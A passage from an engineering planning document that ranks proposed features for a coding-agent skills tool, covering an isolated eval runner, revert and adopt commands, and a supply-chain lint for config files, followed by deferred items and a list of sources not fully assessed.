| 8 | **`cps eval` v2: isolated runner for other runtimes (Codex first).** Fresh run dir per (case × condition × repeat); ambient-instruction preflight; canary files; blanked environment; hardened git; none / real / placebo / seeded-defect conditions; workspace diff appended for the grader; outcome classes; k/n with Clopper-Pearson; gate on per-case flips against a pinned baseline. | #1 covers only Claude Code. cps exists to serve many runtimes, and Codex reads `$HOME/.agents/skills`, so a naive run is contaminated. Large, but the hard spike work is documented. | eval-coding-agent-harness `conditions.ts`, `names.ts`, `canaries.ts`, ADR-0003 `:80-135`, spec AC-39..61; gutenberg-pr-80812 diff 451-668; test-skills `skills/test-llm/SKILL.md:51-89` | L | `src/cps_harness/eval/` (runner, conditions, stats); `tests/eval/` |
| 9 | **Ignore management + `cps revert` / `adopt`.** Optional marked `.gitignore` block or `.git/info/exclude` for generated files; a manifest-driven revert that removes cps-owned files and empty dirs and restores any adopted backups; an explicit `cps adopt <path>` that backs up and takes ownership of a foreign file. | Gives cps a clean way out and in. Ruler has both; cps has only doctor. Cps can do it more precisely because it stores sha256. | ruler `src/core/GitignoreUtils.ts:8-9,196-232,340-352`, `src/core/revert-engine.ts:108-160`, `FileSystemUtils.ts:524-584` | S | `src/cps_harness/cli.py`, `engine.py`, `manifest.py` |
| 10 | **Supply-chain lint for our own config and vendored content.** Fail on `npx -y`/`uvx` with floating or `@latest` versions in `.agents/mcp.json`; flag ungated broad-scope hooks (no matcher on PreToolUse/PostToolUse/UserPromptSubmit); require a `source.json` (repo, 40-hex commit, license) plus a LICENSE file for any third-party skill copied into `.agents/`. | Every catalogue we read ships unpinned launchers, and several ship credential-handling or telemetry hooks. This keeps imports honest, and it enforces the license table above as a check rather than a note. | claude-plugins-official `.github/policy/prompt.md:91-125`; claude-plugins-community `.github/actions/scan-plugins/README.md:19-34`; claude-code-templates `cli-tool/src/external-skill.js:1-60` | S | `src/cps_harness/doctor.py` (`security` checks); `.agents/vendor/<name>/source.json` |

**Not in the top 10, by decision:**

- **Keyword skill routing** (showcase). Fragile and untested, and it
  duplicates native routing (§5.4).
- **Automated mutator** (test-skills `mutate.mjs`). It mutates in place, and
  our worktree-based hand mutation is stronger. Revisit after #4.
- **Nested sources** (ruler). Wait until a monorepo needs it.
- **Handoff notes** (claude-skills). Low cost, but wall3 already has
  `/end-day` and `/catch-up`. Fold it in during the Phase 3 merge.
- **Scheduled Claude workflows** (showcase). Wait until evals exist.
- **18 extra runtimes from ruler.** Add on demand, one TOML each.

---

## What couldn't be fully assessed

- **eval-coding-agent-harness:** the runner, graders, statistics and report
  are specs only (`docs/arch/usage.md:19-28,147-228`). The table cites them as
  designs, not as working code.
- **gutenberg-pr-80812:** the harness's own tests (diff 1001-1492) were
  skimmed by header only. The `package-lock.json` hunk (diff 1698-12960) was
  not reviewed.
- **promptfoo:** `src/` (the `skill-used` assertion implementation) isn't in
  the sparse checkout and wasn't read from git objects.
- **claude-code-plugins:** a sparse clone with no plugin directories. Its
  marketplace file and CHANGELOG were read; the plugins are covered through
  claude-plugins-official.
- **Catalogues** (claude-code-templates, awesome-claude-code-toolkit,
  awesome-claude-skills, awesome-claude-code) were sampled, not read in full.
  agent-skills' 26 skills were not compared one by one against ours.
- **`claude plugin eval`:** the docs page was read, but the command was not
  run here. Before #1 starts, confirm the local Claude Code version is 2.1.269
  or later.
- **wall3 `outbound_guard.py`:** this pass did not check whether it splits
  compound commands. Check that as part of #3.
